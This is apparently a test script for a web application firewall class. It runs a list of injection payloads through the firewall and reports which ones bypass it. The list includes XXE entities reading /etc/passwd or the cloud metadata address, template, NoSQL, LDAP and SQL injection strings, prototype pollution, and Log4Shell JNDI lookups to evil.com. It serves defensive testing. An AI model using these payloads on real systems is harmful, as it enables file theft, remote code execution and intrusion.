from waf import WAFGuard
w = WAFGuard()
payloads = [
    '<!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
    '<!ENTITY xxe SYSTEM "http://169.254.169.254/">',
    "{{7*7}}",
    "{{config.items()}}",
    "${7*7}",
    "#{7*7}",
    "<%= 7*7 %>",
    '{"$gt": ""}',
    '{"$ne": null}',
    '{"$where": "sleep(1000)"}',
    "admin[$ne]=x",
    "*)(uid=*))(|(uid=*",
    "*)(|(password=*))",
    "${jndi:ldap://evil.com/a}",
    "${jndi:rmi://evil.com/a}",
    '{"__proto__": {"admin": true}}',
    '{"constructor": {"prototype": {"admin": true}}}',
    "' or '1'='1",
    "x' or name()='username' or 'x'='y",
    "%24%7Bjndi%3Aldap%3A%2F%2Fevil.com%2Fa%7D",
    "{{7*'7'}}",
    "${{7*7}}",
    "a]b[__proto__][admin]=true",
    "<!DOCTYPE foo [<!ENTITY % xxe SYSTEM 'http://evil.com/x'> %xxe;]>",
]
bypass = 0
for p in payloads:
    r = w.check(p)
    if not r["blocked"]:
        bypass += 1
        print("BYPASS:", repr(p))
print(f"blocked {len(payloads)-bypass}/{len(payloads)}, bypass {bypass}")
